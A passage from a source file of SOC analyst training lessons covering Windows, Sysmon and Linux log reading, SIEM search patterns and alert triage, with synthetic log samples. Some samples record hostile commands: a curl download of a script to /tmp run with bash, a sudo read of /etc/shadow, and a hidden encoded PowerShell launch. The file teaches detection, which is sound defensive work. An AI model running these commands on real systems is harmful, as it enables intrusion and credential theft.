      { context: 'Kerberos activity (4768/4769)', normal: 'TGT requests every ~10 hours per user, TGS requests for each service — the daily hum of AD', suspicious: 'TGS requests for admin accounts from non-admin hosts, or one host requesting tickets for MANY accounts', note: 'Where the ticket is USED (logon events on services) matters more than the request itself' },
    ],
    evidence: [
      {
        label: 'Event 4625 — logon failure with the why', source: 'Windows Security log (synthetic training data)',
        kind: 'winevent',
        content: `EventID: 4625
TimeCreated: 2026-03-14T03:12:04.117Z
TargetUserName: j.moreau
TargetDomainName: CORP
Status: 0xC000006D
SubStatus: 0xC000006A        # wrong password
LogonType: 10                # RemoteInteractive (RDP)
IpAddress: 203.0.113.88
WorkstationName: -
Attempts: 1
(19 further 4625 events for the same target within 4 minutes)`,
        fields: [
          { name: 'TargetUserName', meaning: 'the account under attack — one target across many attempts reads as brute force' },
          { name: 'SubStatus: 0xC000006A', meaning: 'the precise reason: wrong password (vs 0xC0000064 no such user, 0xC0000072 disabled, 0xC0000234 locked)' },
          { name: 'LogonType: 10', meaning: 'RDP specifically — changes the exposure story vs type 3 network logon' },
          { name: 'IpAddress', meaning: 'the source — external here, so perimeter exposure + brute force; internal would shift to lateral movement' },
          { name: 'volume (19 more)', meaning: 'the pattern that turns a typo into an attack signal' },
        ],
        proves: 'A sustained password-guessing campaign against a named account from a named source — and whether it ever SUCCEEDED (check for 4624 from same source)',
        doesNotProve: 'Compromise — check the success line and lockout state before writing impact; a locked-out account is a defended one',
        correlateWith: ['4624 successes from the same source IP', '4771/4768 Kerberos pre-auth failures', 'firewall logs for the source'],
      },
      {
        label: 'Event 4732 — member added to local Administrators', source: 'Windows Security log (synthetic training data)',
        kind: 'winevent',
        content: `EventID: 4732
TimeCreated: 2026-03-14T21:44:02.881Z
MemberName: CORP\\svc_backup   (resolved from MemberSid S-1-5-21-...-2214)
TargetUserName: Administrators
TargetServerName: corp-wks-0142
SubjectUserName: d.reyes
SubjectDomainName: CORP`,
        fields: [
          { name: 'MemberName', meaning: 'WHO gained privilege — a service account landing in Administrators is a persistence pattern worth scrutiny' },
          { name: 'TargetUserName/Server', meaning: 'the group and machine where privilege changed' },
          { name: 'SubjectUserName', meaning: 'who performed the change — correlate with helpdesk and change tickets' },
        ],
        proves: 'A specific privilege change: who was elevated, where, by whom, when',
        doesNotProve: 'Malice — helpdesk sessions and software installs do this legitimately all day; the ticket trail separates them',
        correlateWith: ['helpdesk ticket for the machine', '4720 for the member account if recently created', 'logon events for d.reyes around the change'],
      },
    ],
    interview: [
      'Logon types: name 2, 3, and 10 and give a security interpretation for each.',
      'Hundreds of 4625s overnight — how do you tell password spray from brute force, and why does the difference matter?',
      'Why is "Domain Admins membership change outside a change window" an automatic escalation even with no other evidence?',
    ],
    refs: [
      { label: 'Microsoft Learn — Windows security auditing events (logon events 4624/4625, account management 4720-family)', note: 'the authoritative field and substatus tables' },
      { label: 'RFC 4120 — The Kerberos Network Authentication Service (V5)', note: 'how tickets actually work when you need the ground truth' },
    ],
    summary: {
      keyPoints: [
        'Identity events anchor most alerts: 4624/4625 logons, 4720-family account changes, 4768/4769 Kerberos, 4776 NTLM.',
        'Group failures by account (brute force) versus by source (spray) — the grouping direction names the pattern.',
        'SubStatus codes turn "failure" into the precise reason; learn 0xC000006A and friends cold.',
        'Privilege changes (4728/4732/4756) always get change-ticket correlation — intent lives in the ticket, not the event.',
      ],
      next: 'Next you go inside the endpoint itself: Windows internals and the process/log evidence that tells you what actually executed.',
    },
  },

  'l1-05': {
    intro: 'When an alert says "suspicious process on corp-wks-0142", the investigation happens in Windows internals: what ran, under which identity, from which parent, touching which files and registry keys. The on-shift problem: build and read a process tree, and keep distinct the five identities that get blurred in casual speech — user, logon session, process, file and host. This lesson is the endpoint foundation the whole L1 triage workflow stands on.',
    prereqs: ['l1-18'],
    baseline: [
      { context: 'Parent-child process chains', normal: 'explorer.exe → chrome.exe, services.exe → svchost.exe → service binaries, winlogon.exe → userinit.exe → explorer.exe', suspicious: 'Word/Excel spawning cmd.exe or powershell.exe; outlook.exe spawning wscript.exe; a browser spawning a shell — office-to-script is the classic macro-dropper shape', note: 'Learn the legitimate trees first; anomalies are deviations from known-good lineage, not "any shell is bad"' },
      { context: 'Who runs what (user context)', normal: 'User apps run as the user; system components run as SYSTEM with service parents', suspicious: 'User-session processes suddenly running as SYSTEM, or a user account executing service-management commands', note: 'Match the process token to the session type — elevation events (4672) explain the exceptions' },
      { context: 'Script interpreters', normal: 'Legitimate admin scripts via scheduled tasks, SCCM/Intune, signed tooling', suspicious: 'Encoded command lines (-enc), scripts downloaded straight from the internet (IEX + DownloadString), wscript on files in Temp/AppData', note: 'Judge the full command line and parentage, never the interpreter name alone — powershell.exe is not malicious by existing' },
      { context: 'File locations of executions', normal: 'Program Files, Windows\\System32, signed application directories', suspicious: 'Executables running from C:\\Users\\...\\AppData\\Local\\Temp, C:\\Windows\\Temp, C:\\Perflogs, C:\\$Recycle.Bin', note: 'Location + signer + parentage together — one of the three alone is a weak signal' },
    ],
    evidence: [
      {
        label: 'Sysmon Event ID 1 — process create with lineage', source: 'Sysmon operational log (synthetic training data)',
        kind: 'sysmon',
        content: `EventID: 1
UtcTime: 2026-03-14T09:14:31.702
ProcessGuid: {a1b2c3d4-e5f6-...}
ProcessId: 4712
Image: C:\\Users\\m.chen\\AppData\\Local\\Temp\\update.exe
CommandLine: "C:\\Users\\m.chen\\AppData\\Local\\Temp\\update.exe" -i silent
CurrentDirectory: C:\\Users\\m.chen\\AppData\\Local\\Temp\\
User: CORP\\m.chen
IntegrityLevel: Medium
ParentProcessGuid: {11223344-5566-...}
ParentImage: C:\\Program Files\\Mozilla Firefox\\firefox.exe
Hashes: SHA1=AB12CD34..., MD5=EF56..., SHA256=...8 more bytes...
Company: -   Product: -   Description: -`,
        fields: [
          { name: 'Image', meaning: 'the exact executable path — Temp/AppData execution is the flag, the name "update.exe" is costume' },
          { name: 'CommandLine', meaning: 'full invocation with arguments — the single richest triage field on the endpoint' },
          { name: 'ParentImage', meaning: 'the lineage: firefox.exe spawning an .exe is download-and-run behavior — users download, browsers do not execute' },
          { name: 'User + IntegrityLevel', meaning: 'the security context: a medium-integrity user process, not elevated (yet)' },
          { name: 'Hashes', meaning: 'file identity for reputation lookup — note this identifies the FILE, not the host or user' },
        ],
        proves: 'A specific executable ran, from where, launched by whom and by which parent — the skeleton of an endpoint timeline',
        doesNotProve: 'Malice by itself — a user self-installing a tool does this too; signer, reputation and downstream actions settle it',
        correlateWith: ['Sysmon 3 (network) events by this ProcessGuid', 'Sysmon 11/15 (file/stream creates) under the same GUID', 'browser download history for the user'],
      },
      {
        label: 'Sysmon Event ID 3 — network connection tied to a process', source: 'Sysmon operational log (synthetic training data)',
        kind: 'sysmon',
        content: `EventID: 3
UtcTime: 2026-03-14T09:14:35.933
ProcessGuid: {a1b2c3d4-e5f6-...}   # same GUID as the update.exe process
Image: C:\\Users\\m.chen\\AppData\\Local\\Temp\\update.exe
User: CORP\\m.chen
DestinationIp: 203.0.113.99
DestinationPort: 443
DestinationHostname: cdn-stats-example.net`,
        fields: [
          { name: 'ProcessGuid', meaning: 'the join key: ties this connection to the exact process above — process-to-network linkage is Sysmon\'s superpower' },
          { name: 'DestinationIp/Hostname', meaning: 'where it called — enrich both; recently-registered "cdn-stats" naming is a costume pattern' },
          { name: 'DestinationPort: 443', meaning: 'TLS-shaped traffic; content is encrypted but the destination and timing remain' },
        ],
        proves: 'Which process opened which network conversation — the endpoint half of correlating with firewall/flow data',
        doesNotProve: 'What was sent — payload content requires the network side (proxy, pcap) or TLS metadata only',
        correlateWith: ['firewall/proxy logs for the destination', 'DNS resolution events (Sysmon 22) for the hostname', 'reputation of the file hash'],
      },
    ],
    interview: [
      'Distinguish user identity, logon session, process, file and host identity — why does conflating them wreck an investigation?',
      'What parent-child chains make you lean forward, and what legitimate behavior mimics them?',
      'Walk me through what Sysmon Event ID 1 gives you that Windows native 4688 does not.',
    ],
    refs: [
      { label: 'Sysmon — system internals documentation by Mark Russinovich (Microsoft Learn)', note: 'event schema and configuration options from the source' },
      { label: 'Microsoft Learn — security auditing event 4688 (process creation) and command-line auditing', note: 'the native-event alternative and its trade-offs' },
    ],
    summary: {
      keyPoints: [
        'Process lineage (parent → child) is the first read on any endpoint alert; learn the legitimate trees.',
        'The five identities — user, logon session, process, file, host — stay distinct in every sentence you write.',
        'CommandLine + Image path + parentage + signer together beat any single "suspicious" attribute.',
        'Sysmon GUIDs join processes to their network and file events — the endpoint pivot key.',
      ],
      next: 'Next, the Linux side of the same skill: auth logs, sudo trails and the process evidence you will read on servers.',
    },
  },

  'l1-06': {
    intro: 'Half your estate runs Linux, and the same triage skills apply with different logs and different attacker tradecraft. The on-shift problem: land on an alert for a Linux server and orient fast — read auth logs for logon patterns, follow sudo trails, interpret cron and systemd activity, and know where the shells and histories live. This lesson gives you the Linux mirror of the Windows foundation you just built.',
    prereqs: ['l1-05'],
    baseline: [
      { context: 'SSH authentication in auth.log', normal: 'Accepted publickey for deploy users from CI ranges; scattered failures from typo\'d users', suspicious: 'Many password failures across many usernames (spray), successful password logon for a user who normally uses keys, or accepted logons from unknown source IPs', note: 'Baseline the METHOD per user — key users suddenly succeeding by password is a credential-theft signal' },
      { context: 'sudo usage', normal: 'Reproducible admin commands by named admins: package installs, service restarts, log reads', suspicious: 'sudo cat /etc/shadow, sudo history-clearing, sudo from service accounts that should never need it', note: 'The sudo line records USER= (target) and COMMAND= — read both, not just the actor' },
      { context: 'cron and systemd activity', normal: 'Scheduled maintenance jobs, logrotate, backup agents, monitoring probes — rhythmic and owned', suspicious: 'New crontab entries pointing at /tmp or user-writable paths, or timer units created at odd hours', note: 'The crontab files and unit files are the evidence; the scheduler log only shows that something ran' },
      { context: 'Shell history and dotfiles', normal: 'Histories reflect real work; dotfiles change rarely and with reason', suspicious: 'Emptied or truncated .bash_history, HISTFILE unset in shell startup files, new authorized_keys entries', note: 'History absence is a coverage gap OR anti-forensics — the surrounding evidence decides which claim you can support' },
    ],
    evidence: [
      {
        label: 'auth.log — the SSH and sudo trail', source: '/var/log/auth.log on Ubuntu-style systems (synthetic training data)',
        kind: 'linux',
        content: `Mar 14 03:12:04 web-app-01 sshd[2214]: Failed password for invalid user admin from 203.0.113.88 port 51200 ssh2
Mar 14 03:12:06 web-app-01 sshd[2214]: Failed password for invalid user admin from 203.0.113.88 port 51202 ssh2
Mar 14 03:12:09 web-app-01 sshd[2214]: Failed password for invalid user root from 203.0.113.88 port 51204 ssh2
Mar 14 03:12:12 web-app-01 sshd[2214]: Failed password for invalid user test from 203.0.113.88 port 51206 ssh2
# ... 214 further failures across 47 usernames from the same source ...
Mar 14 03:41:57 web-app-01 sshd[2650]: Failed password for deploy from 203.0.113.88 port 53200 ssh2
Mar 14 03:41:59 web-app-01 sshd[2650]: Accepted password for deploy from 203.0.113.88 port 53202 ssh2
Mar 14 03:42:01 web-app-01 sudo:   deploy : TTY=pts/0 ; PWD=/tmp ;
        USER=root ; COMMAND=/usr/bin/cat /etc/shadow`,
        fields: [
          { name: 'invalid user admin/root/test', meaning: 'usernames that do not exist — spray tooling tries a username wordlist' },
          { name: 'many usernames, one source', meaning: 'password spraying pattern: breadth of accounts, few attempts each' },
          { name: 'Accepted password for deploy', meaning: 'the ONE success that changes everything — and the method: deploy normally authenticates by KEY' },
          { name: 'sudo ... USER=root COMMAND=/usr/bin/cat /etc/shadow', meaning: 'post-access credential harvesting — reading the password hash database' },
          { name: 'PWD=/tmp', meaning: 'working directory — attacker comfort zones live in world-writable paths' },
        ],
        proves: 'A spray campaign that succeeded for one account, followed by hash access — a nearly complete intrusion narrative from two log families',
        doesNotProve: 'What happened after the shadow read (pivot? persistence?) — that needs process and audit logs from the same host',
        correlateWith: ['auditd execve events for the deploy session', 'wtmp/last for session duration', 'authorized_keys changes for persistence'],
      },
      {
        label: 'auditd — process execution on Linux', source: 'Linux audit subsystem (synthetic training data)',
        kind: 'linux',
        content: `type=EXECVE msg=audit(1710399771.204:5210): argc=5 a0="/usr/bin/curl"
  a1="-s" a2="http://203.0.113.50/x.sh" a3="-o" a4="/tmp/x.sh"
type=SYSCALL msg=audit(1710399771.204:5210): exe="/usr/bin/curl"
  uid=1002(deploy) gid=1002(deploy)
type=EXECVE msg=audit(1710399775.910:5211): argc=2
  a0="/bin/bash" a1="/tmp/x.sh"
type=SYSCALL msg=audit(1710399775.910:5211): exe="/bin/bash"
  uid=1002(deploy) gid=1002(deploy)`,
        fields: [
          { name: 'EXECVE argc/a0..a4', meaning: 'the full command line of every execution — the Linux counterpart of CommandLine. auditd argc must equal the number of a-arguments shown: argc=5 for a0..a4, argc=2 for a0..a1 — a mismatch means the log was truncated or hand-edited' },
          { name: 'exe=', meaning: 'the binary that executed — the actor' },
          { name: 'uid=1002(deploy)', meaning: 'the effective user — ties execution to the compromised account' },
          { name: 'curl from raw IP to /tmp', meaning: 'download-then-execute pattern: fetch script, land in world-writable path, run with bash' },
        ],
        proves: 'The exact download-and-execute chain under the compromised identity — end-to-end attacker behavior',
        doesNotProve: 'What x.sh did after bash started — the script contents and its child executions carry that',
        correlateWith: ['the fetched script (if retained)', 'subsequent EXECVE children', 'network connections by uid 1002'],
      },
    ],
    interview: [
      'How do you distinguish password spraying from brute force in auth.log, and what does a single "Accepted password" among spray failures tell you?',
      'A user\'s .bash_history is empty. Two interpretations — name them and the evidence that separates them.',
      'Where does Linux persistence live? Name three locations and their log signatures.',
    ],
    refs: [
      { label: 'Linux audit subsystem — auditd documentation and EXECVE/SYSCALL records (Linux man pages, auditd(8), audit.rules)', note: 'the authoritative source for Linux execution telemetry' },
      { label: 'Ubuntu Server Guide — logging and journald', note: 'where the logs live and how journald differs from files' },
    ],
    summary: {
      keyPoints: [
        'auth.log gives SSH and sudo truth: method changes (key → password) are credential-compromise signals.',
        'Sudo lines record USER= and COMMAND= — read the target user, not just the actor.',
        'auditd EXECVE is the Linux CommandLine: full argv, executable and effective uid.',
        'Linux persistence: crontabs, systemd units, shell startup files, authorized_keys — each with a log or file signature.',
      ],
      next: 'Now that you can read both endpoint worlds, the next lesson covers how their logs actually reach you — the telemetry pipeline from source to SIEM.',
    },
  },

  'l1-07': {
    intro: 'Every conclusion you will ever write is bounded by the telemetry pipeline behind it — what was collected, what was forwarded, what was parsed and what was dropped. The on-shift problem: when an investigation stalls, the first question is not "what did the attacker do" but "do we even have the evidence that would show it". This lesson follows a log from source system to search interface, and teaches you to reason about coverage gaps as a first-class part of every case.',
    prereqs: ['l1-05', 'l1-06'],
    baseline: [
      { context: 'Forwarder health', normal: 'Agents and forwarders heartbeat continuously; queues drain; timestamps stay current', suspicious: 'Stale last-seen values, queue backlogs, or one host\'s events arriving minutes late', note: 'A log gap during an incident window is a finding to document, not a shrug — it shapes what you can honestly conclude' },
      { context: 'Parsing and field extraction', normal: 'Key fields (host, user, src/dst, event code) extracted consistently across sources', suspicious: 'Fields that parse for one source but not another, or timestamp formats that mix time zones silently', note: 'Test your searches against known events; missing results can mean missing parses, not missing activity' },
      { context: 'Retention windows', normal: 'Hot retention covers the triage window; cold storage covers the investigation window', suspicious: 'Incident questions reaching past retention — discovered mid-case', note: 'Know your retention per source BEFORE the incident; extension/exports are an early-action item, not a late one' },
    ],
    evidence: [
      {
        label: 'The pipeline status view you check before concluding anything', source: 'SIEM health monitoring (synthetic training data)',
        kind: 'other',
        content: `SOURCE              LAST EVENT    LAG    VOLUME(24h)   STATUS
dc-01,dc-02         09:20:01Z     3s     4.2M           OK
corp-wks-* (1200)   09:19:58Z     6s     31.0M          OK
web-app-01..04      09:15:44Z     4m37s  2.1M           DEGRADED (queue backlog)
mail-gw-01          02:20:00Z     6h     0.4M           GAP 02:00-02:20 (forwarder restart, known)
db-fin-01           (no data)     -      -              NOT ONBOARDED

CASE NOTE: investigation of web-app-01 at 09:10-09:14 must state the
4m37s lag; investigation touching db-fin-01 has NO server-side
telemetry — escalate for direct access or accept the documented gap.`,
        fields: [
          { name: 'LAG', meaning: 'arrival delay — events may exist but not be searchable yet during fast-moving cases' },
          { name: 'GAP ... known', meaning: 'a documented hole; your timeline must exclude the window explicitly' },
          { name: 'NOT ONBOARDED', meaning: 'a blind spot: no claims can be made about that asset from the SIEM' },
        ],
        proves: 'The honest boundary of what your searches can and cannot see right now',
        doesNotProve: 'That a gap hides attacker activity — it proves absence of evidence, not evidence of absence',
        correlateWith: ['forwarder logs on the affected hosts', 'network flow data as a fallback source', 'the onboarding backlog for db-fin-01'],
      },
      {
        label: 'Timestamp handling gone wrong — the classic', source: 'Two log sources in one investigation (synthetic training data)',
        kind: 'other',
        content: `# Same incident, two sources, as first seen by the analyst:

Windows event (DC-01):
  TimeCreated: 2026-03-14T06:14:02.302   [UTC]

Firewall log:
  Mar 14 06:14:05                        [device local time = UTC+3]

# Naive read: DC event at 06:14:02Z "followed by" firewall deny
# at 06:14:05 -> looks like the logon led to blocked traffic.

# Corrected read: firewall deny actually occurred at 03:14:05Z —
# THREE HOURS BEFORE the logon. The correlation was backwards.

RULE: confirm each source's time zone and sync state at the START
of every timeline; render every timestamp in UTC before joining.`,
        fields: [
          { name: 'TimeCreated (UTC)', meaning: 'Windows events carry UTC natively — a reliable anchor when stated' },
          { name: 'device local time', meaning: 'network gear often logs local time with no offset marker — a silent trap' },
          { name: 'the corrected read', meaning: 'the lesson itself: timezone discipline is timeline discipline' },
        ],
        proves: 'Why timestamp normalization is step zero of correlation — and how easily causal order inverts without it',
        doesNotProve: 'Anything about the incident — this artifact is about method, the thing that keeps incidents honest',
        correlateWith: ['NTP sync state of the sources', 'a common reference event visible in both sources to sanity-check offsets'],
      },
    ],
    interview: [
      'An investigation needs logs from an asset that was never onboarded. What are your options and how do you document the limit?',
      'Why must every timeline be normalized to UTC before correlation? Give a failure mode.',
      'What is the difference between a log gap and an absence of evidence — and why does your ticket language need the distinction?',
    ],
    refs: [
      { label: 'NIST SP 800-137 — Information Security Continuous Monitoring (ISCM) for Federal Information Systems and Organizations', note: 'the framework for thinking about coverage, frequency and completeness of telemetry' },
      { label: 'RFC 5424 — The Syslog Protocol', note: 'timestamp and structure semantics of the most common transport you will inherit' },
    ],
    summary: {
      keyPoints: [
        'Every conclusion is bounded by coverage: collection, forwarding, parsing, retention — check all four before writing impact.',
        'Timestamps normalize to UTC at the start; time zones silently invert causal order.',
        'Log gaps get documented as gaps — absence of evidence is a finding, never proof of innocence or guilt.',
        'Forwarder health is part of triage: a quiet asset is a question, not a comfort.',
      ],
      next: 'With the pipeline understood, the next lesson puts search in your hands: SIEM fundamentals from index to detection.',
    },
  },

  'l1-08': {
    intro: 'The SIEM is where every log family you just learned becomes one searchable estate — and search is the skill that separates analysts who read alerts from analysts who answer questions. The on-shift problem: turn a question like "what else did this host do" into a query against structured events, and understand what the results actually mean. This lesson builds the mental model — indexes, fields, search language basics — that the next lesson turns into craft.',
    prereqs: ['l1-07'],
    baseline: [
      { context: 'Search performance and scope', normal: 'Scoped searches (index, time range, fields) return in seconds', suspicious: 'Searching "All time, All indexes" out of habit — slow, noisy and license-burning', note: 'Scope is a discipline: know which index/sourcetype answers which question before you type' },
      { context: 'Result counts', normal: 'Counts that match expectations from the baseline (volume, hosts, users)', suspicious: 'Zero results for a query that SHOULD have matches — usually a parse, scope or time-range bug, not an absence of activity', note: 'Validate zero-result searches against a known event; then trust them' },
      { context: 'Field usage', normal: 'Queries built on indexed fields (host, user, EventCode, src_ip)', suspicious: 'Free-text searches across raw events as the primary method — misses everything phrased differently', note: 'Field-driven search is both faster and honest about what it includes' },
    ],
    evidence: [
      {
        label: 'The same question, naive and field-driven', source: 'SIEM search interface (synthetic training data)',
        kind: 'query',
        content: `# QUESTION: what did host corp-wks-0142 do between 09:00 and 09:30?

# Naive (slow, incomplete):
  error OR failed OR suspicious
  -> 3 hits, all unrelated; misses everything phrased differently.

# Field-driven (the professional shape):
  index=endpoint host=corp-wks-0142 earliest=09:00 latest=09:30
  | stats count by EventCode
  -> 4,201 events: 4624 (1), 4688 (312), 4689 (301), 4673 (8)...

# Then drill into what matters:
  index=endpoint host=corp-wks-0142 EventCode=4688 earliest=09:00 latest=09:30
  | table _time, NewProcessName, CommandLine, ParentProcessName
  | sort - _time`,
        fields: [
          { name: 'index=, host=, EventCode=', meaning: 'the scope: which data, which asset, which event family' },
          { name: 'earliest/latest', meaning: 'the time range — the single biggest performance and relevance lever' },
          { name: '| stats count by', meaning: 'aggregation first: understand shape before reading rows' },
          { name: '| table ... | sort', meaning: 'projection to exactly the fields your question needs' },
        ],
        proves: 'The repeatable pattern: scope → aggregate for shape → drill with a focused table',
        doesNotProve: 'Completeness of the underlying data — search results are bounded by the pipeline from the last lesson',
        correlateWith: ['sourcetype documentation for field availability', 'the pipeline health view'],
      },
      {
        label: 'From events to a mini-timeline with stats', source: 'SIEM search interface (synthetic training data)',
        kind: 'query',
        content: `# Build the first-pass timeline for a user under investigation:

index=identity OR index=endpoint user=amara.okoye earliest=-24h
| eval kind=case(
    EventCode=4624, "logon-success",
    EventCode=4625, "logon-failure",
    EventCode=4672, "special-privileges",
    EventCode=4688, "process-create", true(), "other")
| bin _time span=15m
| stats count by kind, _time
| sort _time

# RESULT (excerpt): 06:00-06:15: logon-failure x2, logon-success x1,
# special-privileges x1  ->  morning logon with one typo, normal shape.
# The timeline's job: surface the rhythm, so the 02:00 cluster stands out.`,
        fields: [
          { name: 'eval + case()', meaning: 'normalizing different event codes into human-meaningful activity labels' },
          { name: 'span=15m', meaning: 'bucketing time — rhythms and outliers appear at the right granularity' },
          { name: 'the RESULT comment', meaning: 'interpretation written next to the query — the habit that makes work reviewable' },
        ],
        proves: 'A repeatable first-pass timeline any analyst can rerun and extend',
        doesNotProve: 'That "normal shape" is safe — timelines surface anomalies; they do not clear them',
        correlateWith: ['the raw events behind any outlier bucket', 'VPN/proxy context for the same user'],
      },
    ],
    interview: [
      'Walk me through your query discipline: scope, time range, aggregation, drill-in — why that order?',
      'A search you expected to return events returns zero. Name three causes before you conclude "it did not happen".',
      'Why is free-text search a habit to break?',
    ],
    refs: [
      { label: 'Splunk Search Manual — Search fundamentals (indexes, time ranges, stats)', note: 'canonical SPL search semantics, vendor-neutral in concept' },
      { label: 'Microsoft Learn — KQL query fundamentals (if your SIEM is Sentinel)', note: 'the same discipline in the other dominant language' },
    ],
    summary: {
      keyPoints: [
        'Search is scoped: index + sourcetype + time range first, always.',
        'Aggregate for shape (stats by), then drill into rows — reading events one by one does not scale.',
        'Zero results need validation: scope, parse, time zone — before "nothing happened".',
        'Field-driven search beats free text on speed, completeness and honesty.',
      ],
      next: 'The next lesson is deliberately practical: filters, time ranges and the investigation patterns you will run every single shift.',
    },
  },

  'l1-19': {
    intro: 'This lesson is where search becomes muscle memory: the filters, time gymnastics and five or six query patterns that carry most real investigations. The on-shift problem is velocity with correctness — getting from "alert fired" to "here is the surrounding context" in minutes, using search shapes that are reusable rather than clever one-offs. Treat this as the practical lab for the theory you just learned.',
    prereqs: ['l1-08'],
    baseline: [
      { context: 'Time-range choice', normal: 'Investigation window = alert time ± 30-60 min, widened deliberately as hypotheses expand', suspicious: 'Searching "last 24 hours" or "all time" for everything — drowning signal and wasting compute', note: 'Widen on purpose and say why in your notes; the widening itself documents your hypothesis evolution' },
      { context: 'Filter chains', normal: 'Progressive narrowing: host → user → event family → specific field values', suspicious: 'One giant boolean with wildcards everywhere — unreviewable and unrepeatable', note: 'If you cannot explain each filter\'s purpose in a sentence, the query is not done' },
      { context: 'Saved and shared searches', normal: 'Reusable patterns saved with names and owners; peers extend them', suspicious: 'Every analyst rebuilding the same investigation from scratch each time', note: 'Saving your best query IS documentation — the next person inherits capability' },
    ],
    evidence: [
      {
        label: 'The alert-context pattern (your most-run query shape)', source: 'SIEM search interface (synthetic training data)',
        kind: 'query',
        content: `# A High alert fired for host corp-wks-0142 at 09:14.
# CONTEXT PATTERN — everything about that host, around that moment:

index=* host=corp-wks-0142 earliest=08:44 latest=09:44
| stats count by sourcetype
  -> endpoint 1,412 | network 386 | dns 1,102 | auth 12

# Then the four drill-downs that answer most alerts:
# 1) Process activity:
index=endpoint host=corp-wks-0142 EventCode IN (4688,1)
  | table _time NewProcessName CommandLine ParentProcessName
# 2) Network activity by that host:
index=network src=corp-wks-0142 OR dest=corp-wks-0142
  | stats count by dest_ip, dest_port | sort -count
# 3) DNS questions asked:
index=dns src=corp-wks-0142
  | stats count by query | sort -count | head 20
# 4) Identity events:
index=auth host=corp-wks-0142
  | table _time EventCode TargetUserName IpAddress`,
        fields: [
          { name: '± 30 min window', meaning: 'the default context bracket around an alert time' },
          { name: 'stats count by sourcetype', meaning: 'inventory the available evidence BEFORE drilling — know what you have' },
          { name: 'the four drill-downs', meaning: 'process, network, DNS, identity — the standard context quadrants' },
        ],
        proves: 'A repeatable context pattern that works on nearly every endpoint alert',
        doesNotProve: 'A verdict — context is the input to judgment, not the judgment',
        correlateWith: ['the alert rule logic itself', 'asset criticality from CMDB'],
      },
      {
        label: 'The pivot pattern — following an indicator across sources', source: 'SIEM search interface (synthetic training data)',
        kind: 'query',
        content: `# You have ONE indicator: 203.0.113.99 (destination from an alert).

# PIVOT PATTERN — where else does it appear?
index=* (src_ip=203.0.113.99 OR dest_ip=203.0.113.99)
  | stats count by index, host, user
  -> network: 3 hosts contacted it (sales-wks-21, sales-wks-24, corp-wks-0142)
  -> dns:    11 lookups of cdn-stats-example.net -> 203.0.113.99

# Escalate the pivot — which processes made those connections?
index=endpoint dest_ip=203.0.113.99
  | table _time host Image ParentImage User
  -> all connections from Temp-path executables on the 3 hosts

# NOW the alert has become a scope: three hosts, one indicator,
# one file pattern — and a clean handoff package.`,
        fields: [
          { name: 'index=* with the indicator', meaning: 'cross-source search: the pivot that finds scope' },
          { name: 'stats by index, host, user', meaning: 'the scope table — who and what else is involved' },
          { name: 'escalate to processes', meaning: 'indicator → host → process: the chain that turns IOCs into narrative' },
        ],
        proves: 'How one indicator expands into a defensible scope statement',
        doesNotProve: 'That every contact was malicious — each host still needs its own assessment',
        correlateWith: ['reputation data on the indicator', 'the per-host context pattern from the first artifact'],
      },
    ],
    interview: [
      'Alert at 09:14 on a workstation: give me your query plan for the first ten minutes.',
      'What does "pivot" mean operationally, and what makes a pivot escalate an alert into a scoped case?',
      'Why save searches? What do you lose by not doing it?',
    ],
    refs: [
      { label: 'Splunk Search Reference / Microsoft Sentinel KQL reference — functions and command semantics', note: 'keep the reference open; fluency comes from the patterns, not memorizing every function' },
    ],
    summary: {
      keyPoints: [
        'The context pattern (host ± 30 min, four drill-downs) answers most endpoint alerts.',
        'The pivot pattern (indicator → all sources → scope → processes) turns one alert into a case scope.',
        'Widen time ranges deliberately — the widening documents the hypothesis.',
        'Reusable saved searches are team documentation, not personal convenience.',
      ],
      next: 'Next: the complete alert-triage workflow that binds search, enrichment and classification into one repeatable loop.',
    },
  },

  'l1-09': {
    intro: 'This is the lesson everything so far was building toward: the end-to-end triage loop you will run dozens of times per shift. The problem it solves: alerts arrive faster than they can be investigated, each with incomplete context, and the output must be a defensible classification — true positive, false positive, benign — with evidence, or an escalation with context. Here you learn the loop itself: read, enrich, correlate, classify, document, decide.',
    prereqs: ['l1-08', 'l1-18', 'l1-05'],
    baseline: [
      { context: 'Time spent per alert', normal: 'Minutes for standard detections: a repeatable loop applied consistently', suspicious: 'Seconds (rubber-stamping) or an hour on a Medium (queue management failure — ask for help)', note: 'Track your own throughput; the loop\'s value is consistency under volume, not brilliance per alert' },
      { context: 'Classification discipline', normal: 'Every closure carries a reason and the evidence that supports it', suspicious: 'Closures with "no threat found" and nothing else — unverifiable and unteachable', note: 'Write the reason so a reviewer can re-derive your conclusion from your evidence alone' },
      { context: 'Queue triage order', normal: 'Priority order: severity × asset criticality × exposure, oldest-first within bands', suspicious: 'Easiest-first, or newest-first only (starving old criticals)', note: 'The order is a judgment you must be able to defend in review — make it explicit' },
    ],
    evidence: [
      {
        label: 'A worked classification with its evidence trail', source: 'Ticketing system (synthetic training data)',
        kind: 'other',
        content: `ALERT: Suspicious PowerShell - encoded command
  host: corp-wks-0142   user: m.chen   09:14:31Z

TRIAGE LOOP:
1. READ the detection: fires on powershell.exe with -enc argument.
   Raw event CommandLine:
   powershell -nop -w hidden -enc SQBFAFgA...
   Parent: excel.exe
2. ENRICH: m.chen = finance analyst; file opened from email
   attachment "Q1_reconciliation.xlsx" (mail gateway 09:02).
3. CORRELATE: Sysmon 3 shows the decoded command contacted
   203.0.113.99:443; hash of dropped file: no reputation.
4. CLASSIFY: TRUE POSITIVE — malicious macro execution.
5. DECIDE: escalate L2 (severity High: active C2 suspected);
   contain: isolate host via EDR; preserve memory + disk for L2.
6. DOCUMENT: this ticket + evidence indices E1-E9.

WHAT IS NOT YET ESTABLISHED: lateral movement (no 4624 type 3
from this host yet in window), credential theft (no LSASS access
events yet). Scope for L2 starts with those two hunts.`,
        fields: [
          { name: 'READ the detection', meaning: 'rule logic before alarm title — know what actually fired' },
          { name: 'ENRICH/CORRELATE', meaning: 'context that turns a signal into a story: user, source, network, reputation' },
          { name: 'CLASSIFY + DECIDE', meaning: 'the verdict AND the action — classification without action is commentary' },
          { name: 'WHAT IS NOT YET ESTABLISHED', meaning: 'the honest scope boundary handed to L2 — triage is bounded by design' },
        ],
        proves: 'The loop working end to end: from alarm to evidence-backed escalation in minutes',
        doesNotProve: 'Full scope — and says so explicitly; that honesty is what makes the package professional',
        correlateWith: ['mail gateway copy of the phishing email', 'EDR isolation action log', 'L2 handoff ticket'],
      },
      {
        label: 'The three-way classification you will apply constantly', source: 'Training reference (synthetic training data)',
        kind: 'other',
        content: `TRUE POSITIVE (malicious): the detection fired AND the activity
  is malicious. Evidence stack required: behavior + context +
